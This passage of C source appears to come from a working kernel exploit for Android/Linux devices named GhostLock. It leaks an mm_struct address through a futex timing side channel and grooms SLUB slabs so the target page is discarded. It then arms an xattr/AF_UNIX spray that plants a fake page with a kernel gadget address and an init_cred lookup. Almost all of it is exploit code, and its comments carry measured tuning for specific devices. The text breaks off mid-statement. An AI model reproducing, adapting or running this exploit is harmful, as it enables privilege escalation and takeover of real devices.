            while (((st2 = __atomic_load_n(&sh2->state, __ATOMIC_ACQUIRE)) == 0 ||
                    st2 == -1) &&
                   probe_now_ms() - t0 < GL_KS_WAIT_MS) {
                usleep(10000);
#ifdef GL_R6_CAPTURE_PREP
                uint64_t now = probe_now_ms();
                if (now - last_mon >= 50) {
                    last_mon = now;
                    if (r6_monitor_check("B-wait") != 0) {
                        if (leak.pid > 0) {
                            kill(leak.pid, SIGKILL);
                            waitpid(leak.pid, NULL, 0);
                        }
                        if (b_proc.pid > 0) {
                            kill(b_proc.pid, SIGKILL);
                            waitpid(b_proc.pid, NULL, 0);
                        }
                        r9_retry_exit(5);
                    }
                }
#endif
            }
            st2 = __atomic_load_n(&sh2->state, __ATOMIC_ACQUIRE);
            if (st2 == 1 && sh2->mm) {
                g_gl_mm_b = sh2->mm;
                g_gl_pid_b = (int)b_proc.pid;
                printf("[gl] live child mm=%#llx pid=%d\n",
                       (unsigned long long)g_gl_mm_b, g_gl_pid_b);
            } else {
                fprintf(stderr, "[groom] ABORT: live child B leak failed "
                        "state=%d\n", st2);
                fflush(stderr);
                goto fail_after_burst;
            }
            fflush(stdout);
        }
        {
            uint64_t off = sh2->mm & 0x7fff;
            long slot = (long)(off / 896);
            if ((off % 896) != 0 || slot >= 36) {
                fprintf(stderr, "[groom] ABORT-NO-ORDER3: B mm=%#llx is not "
                        "on the order-3 slab grid (off=%#llx slot=%ld)\n",
                        (unsigned long long)sh2->mm,
                        (unsigned long long)off, slot);
                fflush(stderr);
                goto fail_after_burst;
            }
        }
    }
#endif
    if (gdb_mode)
        wait_for_gdb_mm(shared);

    /* `post` fills a brand new slab, which is what unfreezes the target slab so
     * it can later be emptied and discarded.  It is forked here -- after the
     * leaker -- because it must occupy a *later* slab than the leaker's.
     *
     * (An earlier revision forked pre/post AFTER the leak in an attempt to keep
     * the timing channel quiet.  That was wrong for a separate reason: it moved
     * the leaker out of the target slab, so freeing it could never empty that
     * slab.  The signal loss it was trying to avoid turned out to be caused by
     * inherited CPU affinity instead -- see the affinity comment in main().)
     */
    /* `post` (one full slab) exists to roll the allocator into the NEXT slab,
     * which is what tells us where the target slab ends.  That is bookkeeping
     * for the free phase, not an input to the leak, so it is forked after the
     * leak too -- forking it here would put another 36 runnable tasks on the
     * vCPUs while KernelSnitch is timing futex buckets. */

    if (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) < 0) {
        fprintf(stderr, "KernelSnitch exited before seed grooming, state=%d\n",
                shared->state);
        goto fail_with_leak;
    }

    /* ---- do NOT fork the seed slabs yet ----
     *
     * KernelSnitch is a *timing* channel: it measures how long FUTEX_WAKE
     * takes on a congested bucket.  576 freshly forked children competing for
     * the same 8 TCG vCPUs both inflate the baseline and add jitter, and the
     * measurement is what decides whether mm is correct at all.
     *
     * Measured cost of getting this order wrong:
     *   ksnitch alone (no groom yet) : pile = 75380ns, 34.0x, 8/8 confirmed
     *   thick pile, 512 threads      : pile = 35300ns, 16.7x, 15 inconsistent
     *   thick pile, 128 threads      : pile = 27520ns, 13.1x,  1 confirmed
     * (work/logs/ksnitch-qemu-mm-verified.log, reclaim-r27g.log, reclaim-r27h.log)
     *
     * The seeds only matter for the *free* phase that follows a successful
     * leak, so they are forked after the leak comes back.  Their absence
     * during the scan does not change the slab geometry: they are allocated
     * to make partial lists non-empty so that SLUB will actually discard the
     * target slab, which happens later anyway.
     */

    /* In gdb mode the mm arrives from the host instead of the side channel,
     * so that path still needs the wait; the side-channel path above already
     * looped until it got one. */
    if (gdb_mode) {
        uint64_t wait_start = probe_now_ms();
        while (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) == 0 &&
               probe_now_ms() - wait_start < 180000)
            usleep(10000);
        if (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) != 1 || !shared->mm) {
            fprintf(stderr, "gdb never supplied an mm (state=%d)\n",
                    __atomic_load_n(&shared->state, __ATOMIC_ACQUIRE));
            goto fail_with_leak;
        }
    }
    uint64_t target_page = shared->mm & ~(slab_bytes - 1);
    /* Half-alignment: informational only.
     *
     * The target slab is a 32 KiB (order-3) block inside a 64 KiB (order-4)
     * region, so bit 15 of its base says which half it occupies.  An earlier
     * revision ABORTED the whole run on bit15==1, on the theory that only a
     * lower-half target could merge into a reclaimable order-4 block.  That
     * reasoning is wrong, and aborting threw away roughly half of all boots
     * for no benefit:
     *
     *   bit15 == 0 (lower): its buddy is the block above.  If that buddy is
     *     free at discard time the pair merges to order-4 with base = this
     *     block.  expand() splits an order-4 by keeping the LOW half and
     *     putting the HIGH half on free_area[3] (mm/page_alloc.c:expand adds
     *     page[size] and returns page[0]), so the very next order-3 request
     *     gets this block back.
     *
     *   bit15 == 1 (upper): its buddy is the block below.  If that is free the
     *     pair still merges -- the order-4 base is simply the neighbour's
     *     address.  Splitting again returns the LOW half (the neighbour) to the
     *     first order-3 request and leaves THIS block on free_area[3), so the
     *     second request gets it.
     *
     * In other words the upper half merely costs one extra order-3 allocation,
     * and the spray issues hundreds of them (XATTR_MAX_CALLS = 256, each
     * kmalloc-8k object coming from a fresh order-3 slab).  So both halves are
     * accepted; only the merge precondition (the buddy must be free) matters,
     * and that is what the prefill/absorb steps below are for.
     */
    printf("[reclaim] target %#llx is the %s half (bit15=%d); "
           "upper half costs one extra order-3 allocation, not a rerun\n",
           (unsigned long long)target_page,
           (target_page & 0x8000) ? "upper" : "lower",
           (target_page & 0x8000) ? 1 : 0);
    fflush(stdout);

    /* Device arithmetic: the geometry is fixed at build time because
     * /sys/kernel/slab/mm_struct/* is denied by SELinux on the device
     * (/proc/slabinfo is readable, but GL_FIXED_GEOM does not need it; the
     * /proc file is only used for the discard guard).  s->size is 896 (the
     * device's /sys/kernel/slab/mm_struct symlink reads ":A-0000896"), so
     *   S    = mm & ~32767                       (order-3 slab base)
     *   slot = (mm - S) / 896                    (which object of that slab)
     * slot is also how full the target slab was: slot == objects_per_slab-1
     * means the leaker took the LAST slot and the slab is full, which is the
     * only state in which freeing one object can freeze it. */
    {
        long stride = 896;
        long slot = (long)((shared->mm - target_page) / (uint64_t)stride);
        g_gl_slot = slot;
        printf("[leak] S=%#llx slot=%ld/%zu stride=%ld full=%d\n",
               (unsigned long long)target_page, slot, objects_per_slab, stride,
               slot + 1 == (long)objects_per_slab);
        fflush(stdout);

        /* Early abort on an unfavourable slot.
         *
         * Measured (notes/EVIDENCE.md §九·四补): every run that discarded the
         * slab had the leaked object at slot 30, 33 or 34; every run at slot
         * 5..16 failed, because the target slab still had 20..30 free slots, so
         * a free cannot take it from full to partial and put_cpu_partial()
         * never gets the page onto the per-CPU chain.
         *
         * The slot is known right after the leak, long before the expensive
         * part of the groom, so bail out here and let the boot-level retry
         * start over instead of spending ten more minutes on a run that cannot
         * succeed. */
#ifndef GL_FIXED_GEOM
        if (slot < GL_MIN_SLOT) {
            printf("[leak] slot=%ld < %d: aborting this attempt early\n",
                   slot, GL_MIN_SLOT);
            fflush(stdout);
            goto fail_with_leak;
        }
#else
        /* Fixed geometry: slot is an object index shuffled by
         * CONFIG_SLAB_FREELIST_RANDOM and no longer carries any allocation
         * order meaning.  The release window is allocation-order based, so a
         * low slot is not a reason to abort. */
#endif
    }
    printf("[leak] mm=%#llx target_page=%#llx state=%d\n",
           (unsigned long long)shared->mm,
           (unsigned long long)target_page, shared->state);

    /* Order matters from here on, and it is driven by what the page reclaim
     * needs rather than by convenience:
     *
     *   1. the leaker's mm must stay ALLOCATED while post/seeds are forked,
     *      because those are what reveal the target slab's extent and keep the
     *      partial lists non-empty;
     *   2. only then is the leaker killed, which is what drops its mm and
     *      makes the slab a discard candidate.
     *
     * Recipe: leak -> fork post (rolls into the NEXT slab) -> fork seeds
     * (saturate partial lists) -> kill leaker -> prefill dma cache -> burst.
     * This mirrors refs/ghostlock-hlk-al00/exploit/ghost1.c, which also keeps
     * `leak` alive until after the post/seed forks.
     *
     * Under GL_FIXED_GEOM post was already forked right after A, before the
     * ksnitch scan was released (see the early post loop in the leak block
     * above): fork here would leave A's slab partly free for ~23s on a live
     * device and let background mm_struct allocations occupy it. */

    /* post: one full slab, so the allocator moves past the target slab. */
    if (!post_forked) {
        for (size_t i = 0; i < objects_per_slab; i++) {
#ifdef GL_NO_SHRINK
            if (start_sleeper_nofd(&post[i]) < 0) {
#else
            if (start_sleeper(&post[i]) < 0) {
#endif
                perror("allocate post slab");
                goto fail_with_leak;
            }
        }
        post_forked = 1;
    }
    printf("[groom] post=%zu mm_slabs=%ld\n",
           objects_per_slab, cache_slabs("mm_struct"));

#ifdef GL_FIXED_GEOM
    /* Ballast for the node partial list.
     *
     * __slab_free() only discards an emptied slab when
     * `!new.inuse && n->nr_partial >= s->min_partial` (mm/slub.c:3175), and
     * min_partial for this cache is 5.  The counter-based boundary scan used to
     * fork ~100 processes and thereby kept the cache big enough that the node
     * list always had pages on it; without it the cache is smaller and the list
     * can be completely empty -- measured `partial=0` on gl-dsym-r6 and r7, in
     * which case the discard can never fire.
     *
     * So grow it explicitly: fork BALLAST children spread over several fresh
     * slabs and free every second one.  Each page keeps ~18 live objects, i.e.
     * stays partial on the node list instead of being discarded. */
    {
        size_t nb = GL_BALLAST;
        struct proc_ref *bal = calloc(nb, sizeof(*bal));
        g_ballast = bal;
        if (bal) {
            size_t made = 0;
            for (size_t i = 0; i < nb; i++) {
                bal[i].mem_fd = -1;
                if (start_sleeper_nofd(&bal[i]) < 0)
                    break;
                made++;
            }
            /* Keep every ballast child ALIVE.
             *
             * Each of them sits in a full slab, and freeing one object in such
             * a slab is exactly one "push" of one free object onto the per-CPU
             * chain (page->objects - page->inuse == 1).  Pre-freeing half of
             * them, as an earlier revision did, turned those pages partial:
             * a later free into a partial page contributes many free objects at
             * once, which drains the chain early and strands the target page --
             * the mechanism behind the 1-of-3 reproducibility measured on
             * gl-unixprobeq-r2/r3/r5. */
            (void)0;
            g_ballast_n = made;
            printf("[groom] ballast: %zu forked, all kept alive as full-slab "
                   "push sources (want %zu)\n", made, nb);
            fflush(stdout);
#ifdef GL_FIXED_GEOM
            if (g_ballast_n != GL_BALLAST) {
                fprintf(stderr, "[groom] FATAL: ballast fork made %zu of %zu; "
                        "fixed-geometry drain cannot be guaranteed -> "
                        "failing closed\n", g_ballast_n, (size_t)GL_BALLAST);
                fflush(stderr);
                for (;;)
                    pause();
            }
#endif
            report_mm_cache("DIAG after ballast");
        }
    }
#endif

    /* From here on the only thing that matters is where objects are freed, so
     * every seed is pinned to the free-phase cpu and dies there. */
    g_pin_child_cpu = 2;
    for (size_t i = 0; i < SEED_SLABS * objects_per_slab; i++) {
        if (start_sleeper(&seeds[i]) < 0) {
            perror("allocate seed slabs");
            goto fail_with_leak;
        }
    }
    printf("[groom] seeds=%u x %zu mm_slabs=%ld\n", SEED_SLABS,
           objects_per_slab, cache_slabs("mm_struct"));

    /* Kill the held set COMPLETELY, including the last one.
     *
     * r50-take-r25.log pinned the owner of the live object in the target slab
     * with GDB: mm->owner (mm+0x318) -> task pid 0x0a29, comm "exploit", i.e.
     * one of our own children.  The only child deliberately kept alive that
     * far is held[held_count-1] (the slab-boundary marker), so its mm was
     * holding the target slab non-empty and shrink had nothing to discard.
     * The marker has already served its purpose by now. */
    kill_processes(held, held_count);
    /* Release the held children's mm references now, not at teardown.
     *
     * kill_processes() ends the tasks but the parent still holds an open
     * /proc/<pid>/mem for each of them; per proc_mem_open()/mem_release() that
     * file is what keeps the mm_struct alive (mmgrab at open, mmdrop when the
     * LAST file reference goes).  Any held child whose mm happens to sit in the
     * target slab therefore kept that slab non-empty, so shrink discarded
     * nothing -- measured in r50-take-r23.log: total_objects stayed 792 and the
     * target still contained a live mm_struct at spray time. */
    close_process_fds(held, held_count);
    if (boundary.pid > 0) {
        kill(boundary.pid, SIGKILL);
        waitpid(boundary.pid, NULL, 0);
    }
    boundary.pid = -1;

    /* ORDER MATTERS: raise nr_partial BEFORE the target slab can become empty.
     *
     * __slab_free only evaluates "is this slab empty AND may I discard it" at
     * the moment the last object is freed:
     *
     *     if (unlikely(!new.inuse && n->nr_partial >= s->min_partial))
     *             goto slab_empty;
     *
     * nr_partial is 5 at minimum here (read from mm_cachep).  If the target
     * slab is emptied while nr_partial is still 0, the test fails, the slab is
     * parked on the partial list, and nothing ever re-evaluates it -- that is
     * the "mm slabs 21 -> 21 -> 21" we kept seeing, with the page contents
     * showing an empty object (freelist pointer at offset 0, rest zeroed).
     *
     * The seeds are what lift nr_partial, so they have to be released FIRST.
     */
    /* Turn each seed slab into a PARTIAL slab, and get them onto the node
     * partial list where they raise nr_partial above min_partial.
     *
     * This is the step that makes discarding possible at all: SLUB only frees an
     * empty slab back to the page allocator when
     *     !new.inuse && n->nr_partial >= s->min_partial
     * and min_partial is 5 here (read from mm_cachep with GDB).  Measured with
     * nr_partial == 0, the target slab stays parked on the partial list forever,
     * which is exactly what the page contents showed: an empty object still
     * sitting in a slab (freelist pointer at offset 0, rest zeroed).
     *
     * To release an mm_struct at all, the owning task must already be gone --
     * /proc/<pid>/mem only holds mm_count, not mm_users (see proc_mem_open).
     * So: kill the seed tasks first, then close one fd per slab.  Closing while
     * the task was still alive (what an earlier revision did) released nothing,
     * which is why nr_partial measured 0.
     */
    /* Diagnostic: prove the seed fds are still open at this point. */
    {
        int live_fds = 0;
        for (size_t i = 0; i < SEED_SLABS * objects_per_slab; i++)
            if (seeds[i].mem_fd >= 0)
                live_fds++;
        printf("[reclaim] seed fds still open: %d of %zu (first fd=%d)\n",
               live_fds, (size_t)(SEED_SLABS * objects_per_slab),
               seeds[0].mem_fd);
        fflush(stdout);
    }
    kill_processes(seeds, SEED_SLABS * objects_per_slab);
    if (boundary.mem_fd >= 0) {
        close(boundary.mem_fd);
        boundary.mem_fd = -1;
    }
    /* Free SEVERAL objects per seed slab, not one.
     *
     * A *full* slab sits on no list at all.  Freeing a single object from it
     * takes the fast path in __slab_free:
     *
     *     if ((!new.inuse || !prior) && !was_frozen) { ... }   // false || false
     *
     * so nothing is linked, nothing is frozen, and the slab ends up in limbo --
     * still not on the node partial list.  That is why nr_partial never rose
     * from a one-per-slab release and the measured "objects" stayed flat.
     *
     * Freeing several objects eventually trips `!prior` (the slab runs out of
     * its original free pointers) which is what pushes it onto the per-CPU
     * partial list, and the overflow of that list flushes it to the node list.
     * Releasing 8 per seed slab over 16 slabs gives 128 frees, far past
     * cpu_partial (13), so the node partial list really does fill up. */
    for (size_t seed = 0; seed < SEED_SLABS; seed++) {
        for (size_t k = 0; k < 8 && k < objects_per_slab; k++) {
            struct proc_ref *obj = &seeds[seed * objects_per_slab + k];
            if (obj->mem_fd >= 0) {
                close(obj->mem_fd);
                obj->mem_fd = -1;
            }
        }
    }
    /* Release `pre` one object at a time.
     *
     * The reference semantics of /proc/<pid>/mem matter here and are easy to get
     * backwards (fs/proc/base.c: proc_mem_open does mmgrab() then mmput(), so
     * opening the file adds an mm_count reference but does NOT hold mm_users).
     * Consequently:
     *
     *   - while the process is alive its mm_users >= 1, so closing the fd only
     *     drops mm_count and the mm_struct is NOT freed;
     *   - once the task has exited, mm_users is 0 and the fd is the last
     *     reference, so closing it frees the mm.
     *
     * So the order is: kill (exit_mm -> mm_users 0), reap, THEN close each fd
     * one at a time.  Closing before killing -- which an earlier revision did --
     * released nothing at all, which is why the object count never moved.
     *
     * Closing them individually rather than in one go keeps the frees as
     * separate events so SLUB accounts for each one; a burst of 34 at once
     * leaves the target slab on the per-CPU frozen list (cpu_partial is 13 for
     * mm_struct), and a frozen slab is exempt from the discard path. */
#ifndef GL_NO_SHRINK
    kill_processes(pre, pre_count);
    close_process_fds(pre, pre_count);
#else
    /* Keep `pre` alive.  With GL_NO_SHRINK one of these objects is what freezes
     * the target slab at the chosen moment, and the slab has to stay FULL until
     * then: a slab that already has a free object does not freeze, it goes to
     * the node partial list from whichever cpu happens to free into it. */
#endif
    /* `post` is NOT killed here, and that is the whole trick.
     *
     * post occupies the slab immediately after the target slab S, so while post
     * is still allocated S has no free order-3 buddy to merge with and stays on
     * the order-3 free list as one 32 KiB block.  Killing post early (which an
     * earlier revision did) freed the neighbour too, the two merged into an
     * order-4 block, and from then on no order-3 allocation would reliably land
     * on S -- measured as "target page still KPF_BUDDY after 512 datagrams".
     *
     * post is released after the burst instead (see below).
     */
    /* Seeds are NOT killed here.  Killing them would free all
     * SEED_SLABS*36 mm_structs at once, which empties every seed slab and
     * leaves the node partial list with nothing on it -- the exact opposite of
     * what seeds are for.
     *
     * Their job is to keep the node partial list above min_partial (5) so that
     * SLUB will discard an empty slab instead of parking it on that list.  That
     * requires each seed slab to become *partial* (1 object freed, 35 still
     * held), which is what closing one fd per seed slab below does.  The
     * remaining 35 objects per slab must stay allocated until after the
     * reclaim, so the processes stay alive too.
     */

    if (setup_sockets() < 0) {
        perror("socketpair");
        goto fail_after_leak;
    }

    /* Diagnostics are deliberately deferred to after the spray: every one of
     * them (open /dev/kmsg, read /proc/kpageflags) allocates, and this window
     * has to stay allocation-free. */

    unsigned char *aligned_payload = payload;
#ifdef GL_R6_CAPTURE_PREP
    long dma_before = -1;
    int prefill_sends = 0;
    long dma_prefilled = -1;
    long mm_before_free = -1;
    report_mm_cache("before free");
#else
    long dma_before = cache_slabs("dma-kmalloc-4k");
    int prefill_sends = prefill_dma_cache(aligned_payload);
    long dma_prefilled = cache_slabs("dma-kmalloc-4k");
    long mm_before_free = cache_slabs("mm_struct");
    report_mm_cache("before free");
    if (prefill_sends < 0) {
        perror("prefill dma-kmalloc-4k");
        goto fail_after_leak;
    }
#endif

    /* Pin to one CPU for the whole free phase.
     *
     * This is not a performance tweak, it is a correctness requirement coming
     * from mm/slub.c __slab_free:
     *
     *     if ((!new.inuse || !prior) && !was_frozen) {
     *         if (kmem_cache_has_cpu_partial(s) && !prior)
     *             put_cpu_partial(...)      // freeze onto THIS cpu's list
     *     ...
     *     if (likely(!n)) {
     *         if (was_frozen) { stat(FREE_FROZEN); return; }   // early out
     *     }
     *
     * A full slab has !prior, so the FIRST free freezes it onto the *current*
     * CPU's partial list.  Every later free -- including the last one -- then
     * hits `was_frozen` and returns before the discard condition is ever
     * evaluated.  The slab can only be thawed by a drain from a put_cpu_partial
     * running on the SAME cpu.
     *
     * So all the frees that build up the target slab (pre, boundary, seeds) and
     * the drain that flushes it must happen on one CPU.  Without the pin the
     * scheduler migrates us between frees, the drain lands on a different CPU
     * than the freeze, and the empty slab stays parked forever -- which is
     * exactly the "mm slabs 21 -> 21 -> 21" signature.
     *
     * The earliest revision that actually discarded (commit ac8ed56,
     * "mm slabs 19 -> 18") pinned to cpu 2 right at startup.  That pin was
     * later removed to stop the ksnitch child from inheriting it and cramming
     * its 1024 pile threads onto one vCPU -- but removing it globally also threw
     * away this locality.  Pinning here, after the leak and all forks are done,
     * gets both properties: the leaker runs unpinned (full side-channel
     * strength) while the free phase stays on one CPU. */
    {
        cpu_set_t free_affinity;
        CPU_ZERO(&free_affinity);
        CPU_SET(2, &free_affinity);
        if (sched_setaffinity(0, sizeof(free_affinity), &free_affinity) < 0)
            perror("sched_setaffinity (free phase)");
        else
            printf("[reclaim] free phase pinned to cpu 2\n");
        fflush(stdout);
    }

    long mm_mid_free = cache_slabs("mm_struct");
    report_mm_cache("after seed/pre free");

    /* Arm the spray before releasing the leaker: mount tmpfs, create all 256
     * files and build the payload now, so the post-discard window contains only
     * setxattr calls.  Each open(O_CREAT) allocates dentry/inode/file objects
     * that would otherwise compete for the freshly discarded block. */
    /* GhostLock: the store gadget and the fake task pointer are fixed kernel
     * addresses, so they must be resolved before the spray value is built.
     * Both lookups happen well before the discard window. */
    if (gl_ksym("_text", &g_gl_gadget) == 0)
        g_gl_gadget += GADGET_STORE_OFF;
    if (gl_ksym("empty_zero_page", &g_gl_zero) != 0)
        g_gl_zero = 0;
    if (gl_ksym("init_cred", &g_gl_init_cred) != 0)
        g_gl_init_cred = 0;
#ifndef GL_NO_KALLSYMS
    if (gl_ksym("rt_sched_class", &g_cap_rt_sched) != 0)
        g_cap_rt_sched = 0;
    if (gl_ksym("_text", &g_cap_text_rt) != 0)
        g_cap_text_rt = 0;
#endif
    printf("[gl] gadget=%#llx fake_task=%#llx\n",
           (unsigned long long)g_gl_gadget, (unsigned long long)g_gl_zero);
    fflush(stdout);

#ifdef GL_R6_CAPTURE_PREP
    /* R6: build the compact 4KB fake page in the 36544B stream payload.  The
     * template is written after the leak so S is known; this also makes the
     * cap payload resident before step0 mlock (which does not modify it). */
#ifdef GL_R7_TPL_CAPTURE
    gl_build_obj_template(r6_cap_payload, GL_R6_DRAIN_LEN, target_page,
                          &g_gl_page);
#else
    gl_build_page_compact(r6_cap_payload, GL_R6_CAP_LEN, target_page,
                          &g_gl_page);
#endif
    printf("[gl] r6 compact page S=%#llx task=%#llx pair10=%#llx\n",
           (unsigned long long)target_page,
           (unsigned long long)g_gl_page.task,
           (unsigned long long)g_gl_page.locks[GL_CAPTURE_PAIR]);
    fflush(stdout);
    g_xattr_armed = 0;
#else
    g_xattr_payload = malloc(XATTR_PAYLOAD);
    if (g_xattr_payload) {
        /* GL_CHAIN_PROBE must not depend on any kernel symbol: point
         * waiter->task at a zeroed fake task inside the reclaimed page itself,
         * so the PI chain's raw_spin_lock(&task->pi_lock) and the empty
         * pi_waiters tree are satisfied by data we control. */
        uint64_t fake_task_ptr;
#ifdef GL_CHAIN_PROBE
        fake_task_ptr = target_page + 0x1000;
        memset(g_xattr_payload + 0x1000, 0, 0x1000);
#else
        fake_task_ptr = g_gl_zero;
#endif
        gl_build_page(g_xattr_payload, XATTR_PAYLOAD, target_page,
                      g_gl_gadget, fake_task_ptr, &g_gl_page);
#ifdef GL_SPRAY_HAS_FRAG_COPY
        /* The 32448-byte AF_UNIX datagram is two 16 KiB order-2 allocations:
         * head carries payload[0..16064), frag carries payload[16064..32448).
         * If the target's 16 KiB block is taken as the frag, the fake page at
         * offset 0 is in the head block instead.  Build an identical fake
         * page at the frag offset too.  Call this AFTER the first build: the
         * first gl_build_page memset() covers the whole buffer. */
        gl_build_page(g_xattr_payload + SPRAY_FRAG_OFF,
                      SPRAY_BYTES - SPRAY_FRAG_OFF, target_page,
                      g_gl_gadget, fake_task_ptr, &g_gl_page);
#endif
        printf("[gl] page S=%#llx lock=%#llx W=%#llx fops=%#llx\n",
               (unsigned long long)target_page,
               (unsigned long long)g_gl_page.lock,
               (unsigned long long)g_gl_page.waiter,
               (unsigned long long)g_gl_page.fops);
        fflush(stdout);
        if (xattr_spray_prepare() == 0 && xattr_spray_arm() == 0)
            g_xattr_armed = 1;
    }
    printf("[reclaim] spray armed=%d\n", g_xattr_armed);
    fflush(stdout);
#endif

    /* EXPERIMENT: release `post` before the spray, as the earliest working
     * revision (commit ac8ed56) did.
     *
     * That revision is the only one whose logs show the target slab actually
     * being discarded (mm slabs 19 -> 18 in reclaim-r28g and reclaim-r28j).
     * Every later revision that held `post` back "to prevent merging" shows
     * 21 -> 21 -> 21 instead, so that reasoning is under test here. */
    /* `post` is deliberately KEPT ALIVE through the spray.
     *
     * page_alloc.c:expand() hands the requester the LOW half of a split order-4
     * block and parks the HIGH half on the order-3 free list, so an order-3
     * request generally returns the high half of some pair.  If the discarded
     * target block is allowed to merge with its neighbour into order-4, the block
     * that comes back out of a later split is the low half of that pair -- not
     * necessarily S.  Measured: /proc/pagetypeinfo shows order-3 Unmovable free
     * blocks, and order-4 Unmovable at 0, so merges go straight past order 4.
     *
     * Keeping `post` (the slab allocated immediately after S) allocated denies S
     * its order-3 buddy, so S cannot merge upward: __free_pages puts it on the
     * order-3 free list on its own, as one 32 KiB block, which is exactly the
     * block the next kmalloc-8k slab wants.
     *
     * This contradicts an earlier experiment that released `post` early to match
     * commit ac8ed56; that commit discarded the slab but never verified that the
     * spray landed on it, so "discard happens" and "we get the page" were never
     * separated.  post is released after the spray now.
     */

    /* ORDERING (taken from the reference implementation, which was verified
     * with GDB on the target kernels -- see
     * LIO-AL00-Proot/lion-port/src/targets/LIO-AL00/util.c:1290-1345 and
     * refs/ghostlock-hlk-al00/exploit/ghost1.c).
     *
     * Earlier revisions of this probe drained the per-CPU partial list
     * *before* releasing the leaker.  That is backwards, and it is why the
     * target slab kept turning up stranded:
     *
     *   drain-first: the drain unfreezes the target slab while it still holds
     *   its one live object, so it is merely parked on the NODE partial list.
     *   The later free of that last object then finds inuse==0 but the slab is
     *   no longer the one being freed through put_cpu_partial, so no unfreeze
     *   happens and discard_slab() is never reached.
     *
     *   close-then-drain (below): closing the leaker drops the slab to
     *   inuse==0 while it is still FROZEN, taking the FREE_FROZEN path and
     *   deliberately not discarding.  Only after that does the drain overflow
     *   the frozen chain, which runs __unfreeze_partials(); the now-empty slab
     *   moves to the node partial list and discard_slab() fires because
     *   nr_partial >= min_partial.  Its order-3 page then lands on
     *   free_area[3], which is the only state the spray can exploit.
     *
     * So the sequence is fixed:
     *   1. release the leaker            (slab empty, still frozen)
     *   2. drain the per-CPU chain       (unfreeze -> discard -> buddy)
     *   3. spray                         (re-take the freed order-3 block)
     * and nothing may allocate between 2 and 3.
     */

    /* --- 1. Release the leaker -------------------------------------------
     * The leaker parks itself after a successful leak precisely so that the
     * mm stays alive until here (see the parking loop in
     * start_ksnitch_child).  Kill it and reap it: the task's reference is what
     * keeps the mm_struct alive, so closing mem_fd alone is not enough. */
    /* Cover the exit window with our own user threads (see cpu_occupier). */
    pthread_t occ_tids[64];
    long occ_cpu = sysconf(_SC_NPROCESSORS_ONLN);
    if (occ_cpu < 1)
        occ_cpu = 1;
    if (occ_cpu > 64)
        occ_cpu = 64;
    int occ_made = occ_start(occ_tids, occ_cpu);

#ifdef GL_NO_SHRINK
    /* ---- aligned drain wave, allocated BEFORE the leaker dies ------------
     *
     * Mechanism, measured end to end in work/logs/groom2-r5.log: a slab that
     * empties while frozen is NOT discarded; it has to be flushed to the node
     * partial list by unfreeze_partials() while it is still non-empty, and only
     * then be emptied, at which point __slab_free() takes the
     * "!new.inuse && n->nr_partial >= min_partial" path and discard_slab()s it.
     *
     * unfreeze_partials() runs from put_cpu_partial() when
     * oldpage->pobjects > s->cpu_partial, and pobjects counts ONE per slab that
     * goes full -> partial, so the 15th such slab since the last drain is the
     * trigger (cpu_partial is 13 for this cache).
     *
     * The wave therefore has to be slab-ALIGNED: an unaligned wave frees objects
     * from slabs that are already partial, which never inserts anything and
     * never drains -- that is exactly why the original seed drain was a no-op
     * even after it started killing processes.  So allocate one object at a
     * time until num_objs grows by exactly one slab (that object is object 0 of
     * a fresh slab), then fill whole slabs from there. */
    pid_t *dw = NULL;
    int dw_n = 0, dw_base = -1, dw_fired = 0;
#ifndef GL_FIXED_GEOM
    do {
        struct cache_info ci;
        long want;
        int cap;
        if (cache_info("mm_struct", &ci) != 0 || ci.objects_per_slab <= 0)
            break;
        cap = (GL_DRAIN_SLABS + 8) * (int)ci.objects_per_slab;
        dw = calloc((size_t)cap, sizeof(pid_t));
        if (!dw)
            break;
        want = ci.total + (long)ci.objects_per_slab;
        g_pin_child_cpu = 2;
        for (int guard = 0; guard < 8 * (int)ci.objects_per_slab; guard++) {
            pid_t k = fork_sleeper();
            struct cache_info c2;
            if (k <= 0)
                break;
            dw[dw_n++] = k;
            if (cache_info("mm_struct", &c2) == 0 && c2.total >= want) {
                dw_base = dw_n - 1;   /* object 0 of a fresh slab */
                break;
            }
        }
        if (dw_base < 0)
            break;
        for (int i = 0; i < GL_DRAIN_SLABS * (int)ci.objects_per_slab; i++) {
            pid_t k = fork_sleeper();
            if (k <= 0 || dw_n >= cap)
                break;
            dw[dw_n++] = k;
        }
        printf("[reclaim] drain wave: base=%d objs=%d objper=%d slabs=%d\n",
               dw_base, dw_n, ci.objects_per_slab, GL_DRAIN_SLABS);
        fflush(stdout);
    } while (0);
#else
    /* Fixed geometry has no readable slab counters: cache_info().total is -1,
     * so the dw wave's want = total + objects_per_slab can never be reached
     * and the loop only forked up to 8*36 unused children.  The fixed drain
     * recipe uses the ballast full slabs instead (prefill 13 + drain 16). */
#endif
#endif

#ifdef GL_NO_SHRINK
    /* Drop every active_mm borrow BEFORE the leaker dies.
     *
     * free_mm() is executed by the LAST mmdrop(), and that call is also the
     * target slab's first free, i.e. its freeze -- onto whichever cpu runs it.
     * A borrow held by some other cpu would therefore move the freeze off the
     * groom cpu and the drain here could never see the slab.  The leaker still
     * holds mm_users, so churning now cannot free the object yet; it only
     * clears the borrows while that is still harmless. */
    drop_active_mm();
    usleep(200000);
    drop_active_mm();
    printf("[reclaim] borrows churned before the kill\n");
    fflush(stdout);
#endif

#ifdef GL_NO_SHRINK
#ifndef GL_R6_CAPTURE_PREP
    /* Prefill the groom cpu's per-CPU partial chain, BEFORE anything is
     * frozen for the target.
     *
     * The target slab is still full and the leaker still holds its mm, so the
     * target is on no list and these pushes cannot touch it.  All they do is
     * raise the chain counter that put_cpu_partial() compares against
     * cpu_partial.  With GL_PREFILL pushes already there, the target's own
     * freeze becomes the last push before the drain and one further push
     * drains the chain -- with the target on it. */
#ifdef GL_FIXED_GEOM
    {
        int pushes = 0;
        for (int s = 0; s < GL_FIXED_PREFILL; s++) {
            size_t idx = 1 + (size_t)s * objects_per_slab;
            if (!g_ballast || idx >= g_ballast_n || g_ballast[idx].pid <= 0)
                continue;
            kill(g_ballast[idx].pid, SIGKILL);
            waitpid(g_ballast[idx].pid, NULL, 0);
            g_ballast[idx].pid = -1;
            pushes++;
        }
        printf("[groom] fixed-geom prefill: %d/%d push(es) from ballast "
               "(ballast_n=%zu)\n", pushes, GL_FIXED_PREFILL, g_ballast_n);
        fflush(stdout);
        if (pushes != GL_FIXED_PREFILL) {
            fprintf(stderr, "[groom] FATAL: prefill pushes %d != %d; "
                    "failing closed before any target free\n",
